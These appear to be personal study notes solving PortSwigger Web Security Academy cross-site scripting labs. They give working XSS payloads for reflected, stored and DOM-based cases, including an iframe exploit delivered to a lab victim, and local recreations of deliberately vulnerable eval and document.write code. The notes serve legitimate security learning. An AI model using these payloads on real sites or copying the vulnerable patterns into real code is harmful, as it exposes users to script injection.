## [reflected](https://portswigger.net/web-security/cross-site-scripting/reflected)

<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/cross-site-scripting/reflected/lab-html-context-nothing-encoded):<br>Reflected XSS into HTML context with nothing encoded

</summary>

***This lab contains a simple [reflected cross-site scripting](https://portswigger.net/web-security/cross-site-scripting/reflected)
vulnerability in the search
<br>functionality.
<br>To solve the lab, perform a cross-site scripting attack that calls the `alert` function.***

When clicking on *Search* we notice we have a `?search=` parameter.<br>
So by encapsulating `alert(1)` within script tags we pass the lab.

- Url encoded, has been the default in the browser.
    ```html
    /?search=<script>alert(1)</script>
    ```

</details>

<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/cross-site-scripting/contexts/lab-attribute-angle-brackets-html-encoded):<br>Reflected XSS into attribute with angle brackets HTML-encoded

</summary>

- Solution

    1. Use the search bar and type an alphanumeric value, i.e. `test123`.
    2. Use Firefox's inspector with `⌘ ⌥ C` and search with `⌘ F` for `test123`.
    3. Analyse the code that `test123` is found in.
        ```html
        <form action=/ method=GET>
            <input type=text placeholder='Search the blog...' name=search value="test123">
            <button type=submit class=button>Search</button>
        </form>
        ```
        Notice *test123* is enclosed inside parenthesis.
    4. Craft an XSS payload to escape parenthesis. Payload example:
        ```javascript
        "onmouseover="alert(1)
        ```
    5. Payload works because:
        ```html
        <form action=/ method=GET>
            <input type=text placeholder='Search the blog...' name=search value=""onmouseover="alert(1)">
            <button type=submit class=button>Search</button>
        </form>
        ```

</details>

<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-string-angle-brackets-html-encoded):<br>Reflected XSS into a JavaScript string with angle brackets HTML encoded

</summary>

- Solution

    1. Test with `test1234`.
    2. Open developer tool to view script.
    3. [z3nsh3ll](https://youtu.be/eIHGNgibcjA?t=200)'s explanation for crafting an XSS payload.

</details>

## [stored](https://portswigger.net/web-security/cross-site-scripting/stored)

<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/cross-site-scripting/stored/lab-html-context-nothing-encoded):<br>Stored XSS into HTML context with nothing encoded

</summary>

***This lab contains a [stored cross-site scripting](https://portswigger.net/web-security/cross-site-scripting/stored)
vulnerability in the comment functionality.<br>
To solve this lab, submit a comment that calls the `alert` function when the blog post is<br>
viewed.***

- Simply make a comment
    ```html
    <script>alert(1)</script>
    ```

> NOTE:<br>
>   Stored XSS is in the database so it will not be immediately visible.<br>
>   So when viewing the blog post again `alert(1)` will be displayed.

</details>

<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/cross-site-scripting/contexts/lab-href-attribute-double-quotes-html-encoded):<br>Stored XSS into anchor href attribute with double quotes HTML-encoded

</summary>

- Solution
    
    1. Use placeholder values to find out how the input data is handledl
    2. Use Firefox's inspector with `⌘ ⌥ C` and search with `⌘ F` for the placeholder values.
    3. Identify a vulnerable code snippet.
        ```html
        <section class="comment">
            <p>
                <img src="/resources/images/avatarDefault.svg" class="avatar"> <a id="author" href="website">name</a> | 12 November 2024
            </p>
            <p>comment</p>
            <p></p>
        </section>
        ```
    4. Replace *"website"* with *javascript:alert(1)*. This will store an XSS inside the link *name*.

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-capturing-passwords):<br>Exploiting cross-site scripting to capture passwords (Pro) optional

</summary>

******

</details>

## [dom-based](https://portswigger.net/web-security/cross-site-scripting/dom-based)

<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-document-write-sink):<br>DOM XSS in `document.write` sink using source `location.search`

</summary>

***This lab contains a [DOM-based cross-site scripting](https://portswigger.net/web-security/cross-site-scripting/dom-based) vulnerability in the search query tracking functionality. It uses the JavaScript `document.write` function, which writes data out to the page. The `document.write` function is called with data from `location.search`, which you can control using the website URL.<br> To solve this lab, perform a cross-site scripting attack that calls the `alert` function.***

- Solution

    1. Do a random search i.e. `test123`.
    2. (Firefox) open inspector with `⌘ ⌥ C` and use search with `⌘ F`
    3. Craft XSS payload, based on js script.

- Solution (second way)

    1. Do a random search query.
    2. Open Firefox's *Debugger* `⌘ ⌥ Z` and use search [`⌘ ⇧ F`](https://firefox-source-docs.mozilla.org/devtools-user/keyboard_shortcuts/index.html#debugger).
    3. Search for `location.search`. Observe the vulnerable code snippet.
        ```js
        function trackSearch(query) {
        document.write('<img src="/resources/images/tracker.gif?searchTerms='+query+'">');
        }
        var query = (new URLSearchParams(window.location.search)).get('search');
        if(query) {
            trackSearch(query);
        }
        ```
    4. Craft the XSS payload based on the code above.
        ```html
        /?search="><script>alert(1)</script>
        ```

- Experimentation

```html
<!DOCTYPE html>
<html lang="en">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>Search Tracker</title>
    </head>
    <body>
        <form id="search-form" action="" method="get">
            <input type="text" name="search" placeholder="Enter search query" required>
            <button type="submit">Search</button>
        </form>
        <div id="message"></div>
        <script>
        function trackSearch(query) {
            document.write('<img src="/resources/images/tracker.gif?searchTerms='+query+'">');
        }
        var query = (new URLSearchParams(window.location.search)).get('search');
        if(query) {
            trackSearch(query);
        }
        </script>
    </body>
</html>
```

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-document-write-sink-inside-select-element):<br>DOM XSS in `document.write` sink using source `location.search` inside a select element

</summary>

***This lab contains a DOM-based cross-site scripting vulnerability in the stock checker functionality. It uses the JavaScript `document.write` function, which writes data out to the page. The `document.write` function is called with data from `location.search` which you can control using the website URL. The data is enclosed within a select element.<br> To solve this lab, perform a cross-site scripting attack that breaks out of the select element and calls the `alert` function***

- Solution ([Video explaination](https://youtu.be/ojiOCfg-FXU))

    1. View a product and *Check stock*.
    2. Find a vulnerable script.
        ```js
        var stores = ["London","Paris","Milan"];
        var store = (new URLSearchParams(window.location.search)).get('storeId');
        document.write('<select name="storeId">');
        if(store) {
            document.write('<option selected>'+store+'</option>');
        }
        for(var i=0;i<stores.length;i++) {
            if(stores[i] === store) {
                continue;
            }
            document.write('<option>'+stores[i]+'</option>');
        }
        document.write('</select>');
        ```
    3. Craft the XSS payload.
        ```html
        /product?productId=1&storeId=</option><script>alert(1)</script>
        ```

> NOTE:<br>
> Trying things out, and observing changes in the page, it's best for crafting XSS payloads.<br>
> In this case use *Inspector* `⌘ ⌥ C` and *search HTML* `⌘ F`.

</details>

<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-innerhtml-sink):<br>DOM XSS in `innerHTML` sink using source `location.search`

</summary>

***This lab contains a [DOM-based cross-site scripting](https://portswigger.net/web-security/cross-site-scripting/dom-based) vulnerability in the search blog functionality. It uses an `innerHTML` assignment, which changes the HTML contents of a `div` element, using data from `location.search`.<br> To solve this lab, perform a cross-site scripting attack that calls the `alert` function.***

- Solution

    1. Use the search functionality and search for *script* tags using the *debugger*. 
    2. Vulnerable JavaScript.
        ```js
        function doSearchQuery(query) {
            document.getElementById('searchMessage').innerHTML = query;
        }
        var query = (new URLSearchParams(window.location.search)).get('search');
        if(query) {
            doSearchQuery(query);
        }
        ```
    3. XSS payload.
        ```html
        /?search=<img src=1337 onerror=alert(1)>
        ```

</details>

<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-jquery-href-attribute-sink):<br>DOM XSS in jQuery anchor `href` attribute sink using `location.search` source

</summary>

***This lab contains a [DOM-based cross-site scripting](https://portswigger.net/web-security/cross-site-scripting/dom-based) vulnerability in the submit feedback page. It uses the jQuery library's `$` selector function to find an anchor element, and changes its `href` attribute using data from `location.search`.<br> To solve this lab, make the "back" link alert `document.cookie`.***

- Solution

    1. Use script.
    2. Vulnerable endpoint, and the code associated with it.
        ```html
        https://uuid.web-security-academy.net/feedback?returnPath=/feedback
        <script>
            $(function() {
                $('#backLink').attr("href", (new URLSearchParams(window.location.search)).get('returnPath'));
            });
        </script>
        ```
    3. [Exploitation](https://portswigger.net/web-security/cross-site-scripting/dom-based#dom-xss-in-jquery).
        ```html
        /feedback?returnPath=javascript:alert(1)
        ```

> NOTE:<br>
> Script does not work if lab requires to modify a *sumbit* paremeter.

</details>

<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-jquery-selector-hash-change-event):<br>DOM XSS in jQuery selector sink using a hashchange event

</summary>

***This lab contains a [DOM-based cross-site scripting](https://portswigger.net/web-security/cross-site-scripting/dom-based) vulnerability on the home page. It uses jQuery's `$()` selector function to auto-scroll to a given post, whose title is passed via the `location.hash` property.<br>To solve the lab, deliver an exploit to the victim that calls the `print()` function in their browser.***

- Solution

    1. Run script and identify vulnerable code.
        ```js
        $(window).on('hashchange', function(){
            var post = $('section.blog-list h2:contains(' + decodeURIComponent(window.location.hash.slice(1)) + ')');
            if (post) post.get(0).scrollIntoView();
        });
        ```
    2. *Go to exploit server* and in the body, write the exploit.
        ```html
        <iframe src="https://uuid.web-security-academy.net/#" onload="this.src+='<img src=1 onerror=print(1)>'">
        ```
    3. Click *Store* and *Deliver exploit to victim*.
    
</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-angularjs-expression):<br> [DOM XSS](https://portswigger.net/web-security/cross-site-scripting/dom-based) in [AngularJS](https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection) expression with angle brackets and double quotes HTML-encoded

</summary>

***This lab contains a [DOM-based cross-site scripting](https://portswigger.net/web-security/cross-site-scripting/dom-based) vulnerability in a AngularJS expression within the search functionality.<br>AngularJS is a popular JavaScript library, which scans the contents of HTML nodes containing the `ng-app` attribute (also known as an AngularJS directive). When a directive is added to the HTML code, you can execute JavaScript expressions within double curly braces. This technique is useful when angle brackets are being encoded.<br>To solve this lab, perform a cross-site scripting attack that executes an AngularJS expression and calls the `alert` function.***

- Solution

    1. Look at the source, notice within the head tags there is a CDN for AngularJS.
    2. Test for `{{1+1}}` in search bar.
    3. Since there is 2 in the search call then we could investigate further and paste the payload.
        ```js
        {{$eval.constructor('alert()')()}}
        ```
    4. [z3nsh3ll's explaination](https://youtu.be/QpQp2JLn6JA?t=245) for the payload.

- Experimentation

    1. angular.html.
        ```html
        <!DOCTYPE html>
        <html>
            <head>
                <script src="https://ajax.googleapis.com/ajax/libs/angularjs/1.8.2/angular.min.js"></script>
            <head>

            <body ng-app="myApp" ng-controller="myCtrl">
                <p id="test"></p>
                {{ firstName }}
                {{ 1+1 }}
                {{ $eval.constructor('alert()')() }}

            </body>

            <script>
            var app = angular.module('myApp', []);
            app.controller('myCtrl', function($scope) {
                $scope.firstName = "Adam";
            });
        </script>
        
        </html>
        ```

    2. Check out methods for calling the function constructor.
        ```js
        let scope = angular.element(document.getElementById('test')).scope();
        ```

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-dom-xss-reflected):<br>Reflected DOM XSS

</summary>

- Solution

    1. In the search input type `test123`.
    2. Checking responses under network tab study the response from `searchResults.js` and notice an `eval`.
    3. See why [`eval`](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/eval) is vulnerable.
    4. The input `test123` is also reflected as JSON in the `search-results` query.
    5. Craft an XSS payload by:
        1. Adding a double quote: `test123"`. Notice `\` is added automatically.
        2. Append JavaScript: `test123\"-alert(1)`.
        3. Add a curly bracket and comment every out: `test123\"-alert(1)}//`
    6. Paste `test123\"-alert(1)}//` in the search input of the website, achieving a reflected DOM XSS.

- Experimentation (lab recreation)

    1. index.html
    ```html
    <!DOCTYPE html>
    <html>
        <body>
            <h1> eval </h1>
            <p id="page"></p>
        </body>
    <script>

    var xmlhttp = new XMLHttpRequest();
    var url = 'http://localhost:8000/data.json';

    xmlhttp.onreadystatechange = function(){
        if (this.readyState == 4 && this.status == 200){
            console.log(this.response);

            // Check type of data.
            //console.log(typeof this.reponse);

            //Correct way without using eval. Without JSON parse data will be JSON not string.
            //let myObj = JSON.parse(this.reponse);

            //VULNERABILITY eval
            eval('let myObj = ' + this.reponse);

            // Render data to the DOM
            document.getElementById('page').innerText = myObj.information;
        }
    }

    xmlhttp.open('GET', url, true);
    xmlhttp.send();

    </script>
    </html>
    ```

    2. data.json
    ```json
    {
        "information" : "test123"
    }
    ```

    3. Run everything using
    ```sh
    php -S localhost:8000
    ```

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-dom-xss-stored):<br>Stored DOM XSS

</summary>

- Solution

    1. Post a normal comment.
    2. *`⌘ + ⌥ + I`* To open Inspector and press the *Reload* button under the *Network* tab for detailed info.
    3. Notice an endpoint `/loadCommentsWithVulnerableEscapeHtml.js`
        ```js
        function escapeHTML(html) {
            return html.replace('<', '&lt;').replace('>', '&gt;');
        }
        ```
    4. It might look secure, because it attempts to encode angle brackets. It's not, because *["only the first occurrence will be replaced"](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/String/replace)*.
    5. After trying `<h1><h1>asdf1234<h1/><h1/>` and observing that it works, an XSS can be crafted.
    6. XSS
        ```html
        <h1><img src="0" onerror="alert(document.domain)">meow</img></h1>
        ```

</details>

## [content-security-policy](https://portswigger.net/web-security/cross-site-scripting/content-security-policy)

<details>
<summary>

### Expert [lab](https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-very-strict-csp-with-dangling-markup-attack):<br>Reflected XSS protected by very strict CSP, with dangling markup attack (Pro)

</summary>

******

</details>
